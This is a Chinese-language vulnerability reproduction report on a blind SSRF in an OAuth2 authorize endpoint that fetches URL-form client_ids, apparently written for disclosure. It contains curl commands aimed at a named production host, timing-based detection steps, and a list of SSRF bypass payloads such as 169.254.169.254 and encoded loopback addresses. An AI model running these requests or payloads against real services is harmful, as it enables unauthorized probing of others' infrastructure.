# OAuth2 authorize 的 client_id 元数据文档抓取（盲 server-side request validation）

## 0. 适用面
OAuth2 授权端点在 `client_id` 为 URL 形态时，按动态客户端注册的思路去服务端抓取 `client_id` 指向的“客户端元数据文档”。实现若不校验 scheme/host、也不做白名单，就得到一个匿名可触发的**盲 SSRF 原语**：无回显，只能通过响应时间判断是否真正发出了请求。

## 1. 前置
- 目标可达；无需任何 Cookie / Token。
- `client_id` 必须是 **path-only 的 `https://` URL**：带 query 不抓，`http://` 不抓。
- 需要一个延迟可控且可观测的外部 HTTPS 端点（如 `https://httpbin.org/delay/N`，或自建）。
- **curl 必须 `--noproxy '*'`**：走平台代理会 TLS 不稳定 / 污染计时。
- 读响应头 `x-envoy-upstream-service-time`（Envoy 记录的上游耗时），比墙钟更干净。

## 2. 复现（固定其余参数，只改 client_id）

```bash
H=https://<CASH_API_HOST>          # 例: production.cash-api.aws.ether.fi
Q='response_type=code&redirect_uri=https%3A%2F%2Fexample.com%2Fcb&scope=balances%3Aread&state=s1&code_challenge=E9Melhoa2OwvFrEMTJguCHaoeK1t8URWbuGJSstw-cM&code_challenge_method=S256'

# B1 基线：非 URL 形态 client_id（期望上游 3-5ms）
curl -sS --noproxy '*' -D - -o /dev/null --http2 \
  "$H/api/oauth2/authorize?$Q&client_id=nonexistent-client-xyz" \
  | grep -iE '^(HTTP)|x-envoy-upstream-service-time'

# T1 阳性：client_id 指向 5s 延迟端点（期望上游 ~5000ms）
curl -sS --noproxy '*' -D - -o /dev/null --http2 \
  "$H/api/oauth2/authorize?$Q&client_id=https%3A%2F%2Fhttpbin.org%2Fdelay%2F5" \
  | grep -iE '^(HTTP)|x-envoy-upstream-service-time'

# T2 反向对照：3s 延迟（期望 ~3000ms，排除固定超时）
curl -sS --noproxy '*' -D - -o /dev/null --http2 \
  "$H/api/oauth2/authorize?$Q&client_id=https%3A%2F%2Fhttpbin.org%2Fdelay%2F3" \
  | grep -iE '^(HTTP)|x-envoy-upstream-service-time'

# 多环境同构：把 H 换成 dev.cash-api... 重复 T2
```

三条请求的 body 都应是：
```
HTTP/2 400
{"error":"invalid_client"}
```

## 3. 判据
- 响应恒为 `400 {"error":"invalid_client"}`（盲，无回显）。
- **唯一判据是时延跟随**：`delay/5` → ~5005ms，`delay/3` → ~3232ms，非 URL `client_id` → ~4ms。
  **两个不同延迟都精确跟随**，才能排除“固定超时 / 随机抖动 / 连接复用”。
- dev 环境同参数同样跟随（~3236ms），说明同构。
- 不跟随重定向：`/redirect/5` 与 `/get` 同为 ~200ms，说明只发一次 GET、不跟 3xx。

## 4. 边界（实测不成立的方向，别再试）
- `client_id` 带 query（`...delay/3?x=1`）→ 不抓（3ms）。想加 cache-bust 只能改 path，不能加 query。
- `http://` scheme → 不抓（4ms）。
- `POST /api/oauth2/token` 带 URL `client_id`（authorization_code / refresh_token 两种 grant）→ 7ms 内 `400 invalid_request`，不抓。
- 上级入口 `mcp.<domain>/oauth2/authorize` → 302 透传（upstream-time 1），不抓。
- 边缘 WAF（`server: awselb/2.0`）对 IP 字面量与私网域名直接 **403**：`127.0.0.1`、`169.254.169.254`、`192.0.2.1`、`[::1]`、`0x7f000001`、`2130706433`、`*.nip.io`、`*.sslip.io`。
- 内网主机名可达性未取得可与 NXDOMAIN 区分的时序证据 → 只能证明“能向外发请求”，**不能**证明可读内网。

## 5. 失败原因
- 计时被本地代理 / 连接复用干扰 → 强制 `--noproxy '*'`，用 Envoy 上游耗时头而不是总耗时。
- 只测一个延迟不做反向对照 → 会误判；必须 5s / 3s 双点 + 非 URL 基线。
- DNS 解析失败（NXDOMAIN）与连接超时混在一起 → 外部端点首选本就存活、延迟可控的 URL。
- 目标对 client_id 做了 host 白名单 / 只接受注册过的 client → 时延不跟随，判阴性。

## 6. 影响
获得匿名可触发的 HTTPS-only 盲出站请求原语（可从目标出口探测 / 请求任意公网 HTTPS 端点）。尚未证明可读内网数据或改变授权流程 → 定 medium（盲 SSRF 原语）。